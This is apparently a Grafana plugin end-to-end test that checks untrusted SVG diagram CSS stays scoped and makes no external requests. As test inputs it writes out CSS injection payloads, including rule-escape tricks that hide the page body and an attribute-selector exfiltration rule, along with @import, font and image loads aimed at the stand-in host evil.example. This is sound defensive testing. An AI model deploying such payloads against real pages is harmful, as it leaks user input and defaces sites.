import { test, expect } from '@grafana/plugin-e2e';

test.use({ openFeature: { flags: { 'canvas.svgElement': true } } });

const DASHBOARD_UID = 'canvas-svg-css-scope';
const EVIL_HOST = 'evil.example';

// CSS escapes and url() tokens the old hand-written splitter misread, plus every way a diagram could
// request something from outside. The browser's parser decides where each rule ends and which
// escapes form a url(), so this runs in a real browser.
const ATTACK_CSS = [
  'a{color:red\\}} body{display:none}',
  'a\\{}{color:red} body{visibility:hidden}',
  `rect{fill:url(x}y)} body{opacity:0}`,
  `input[value^="a"]{background:url(https://${EVIL_HOST}/leak)}`,
  `@font-face{font-family:Inter;src:url(https://${EVIL_HOST}/font.woff2)}`,
  `@import url(https://${EVIL_HOST}/page.css);`,
  `.esc{--x:u\\72l(https://${EVIL_HOST}/escaped.png);background-image:var(--x)}`,
].join(' ');

const svg = `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 100 50">
<style>${ATTACK_CSS} .ok{fill:rgb(0, 128, 0)}</style>
<foreignObject width="100" height="20"><div xmlns="http://www.w3.org/1999/xhtml"><style>${ATTACK_CSS}</style>label<img src="https://${EVIL_HOST}/label.png"/><span class="esc">x</span></div></foreignObject>
<image href="https://${EVIL_HOST}/href.png" width="10" height="10"/>
<image xlink:href="https://${EVIL_HOST}/xlink.png" width="10" height="10"/>
<rect style="fill:url(https://${EVIL_HOST}/fill.svg#p)" width="10" height="10"/>
<rect style="background-image:url(https://${EVIL_HOST}/bg.png)" width="10" height="10"/>
<rect class="ok" data-cell-id="box" y="20" width="100" height="30"/>
</svg>`;

const dashboard = {
  uid: DASHBOARD_UID,
  title: 'Canvas SVG CSS scope',
  panels: [
    {
      type: 'canvas',
      id: 1,
      title: 'Untrusted diagram CSS',
      gridPos: { h: 10, w: 12, x: 0, y: 0 },
      options: {
        inlineEditing: false,
        root: {
          type: 'frame',
          name: 'Canvas Root',
          elements: [
            {
              type: 'svg',
              name: 'diagram',
              placement: { top: 0, left: 0, width: 300, height: 150 },
              config: { content: { mode: 'fixed', fixed: svg }, fit: 'contain', bindings: [] },
            },
          ],
        },
      },
    },
  ],
};

test.describe('Canvas SVG element - CSS scoping', () => {
  test('keeps diagram CSS inside the element', async ({ gotoDashboardPage, page }) => {
    const created = await page.request.post('/api/dashboards/db', { data: { dashboard, overwrite: true } });
    expect(created.ok()).toBe(true);

    const externalRequests: string[] = [];
    page.on('request', (request) => {
      if (request.url().includes(EVIL_HOST)) {
        externalRequests.push(request.url());
      }
    });

    await gotoDashboardPage({ uid: DASHBOARD_UID });
    const rect = page.locator('[data-svg-scope] rect.ok');
    await expect(rect).toBeAttached();

    // Waiting for the diagram's own rule also means its stylesheet is live before the page is checked.
    await test.step('legitimate diagram CSS still applies', async () => {
      await expect(rect).toHaveCSS('fill', 'rgb(0, 128, 0)');
    });

    await test.step('the page is not restyled', async () => {
      const body = await page.evaluate(() => {
        const style = getComputedStyle(document.body);
        return { display: style.display, visibility: style.visibility, opacity: style.opacity };
      });
      expect(body).toEqual({ display: 'block', visibility: 'visible', opacity: '1' });
    });

    await test.step('every rule the browser parsed is scoped to the element', async () => {
      const unscoped = await page.evaluate(() => {
        const found: string[] = [];
        const walk = (rules: CSSRuleList, scope: string) => {
          for (const rule of Array.from(rules)) {
            if (rule instanceof CSSStyleRule) {
              if (!rule.selectorText.split(',').every((s) => s.trim().startsWith(scope))) {
                found.push(rule.cssText);
              }
            } else if (rule instanceof CSSGroupingRule) {
              walk(rule.cssRules, scope);
            } else if (!(rule instanceof CSSKeyframesRule)) {
              found.push(rule.cssText);
            }
          }
        };
        for (const root of Array.from(document.querySelectorAll('[data-svg-scope]'))) {
          const scope = `[data-svg-scope="${root.getAttribute('data-svg-scope')}"]`;
          for (const style of Array.from(root.querySelectorAll('style'))) {
            if (style.sheet) {
              walk(style.sheet.cssRules, scope);
            }
          }
        }
        return found;
      });
      expect(unscoped).toEqual([]);
    });

    await test.step('nothing is requested from outside', async () => {
      expect(externalRequests).toEqual([]);
    });
  });
});
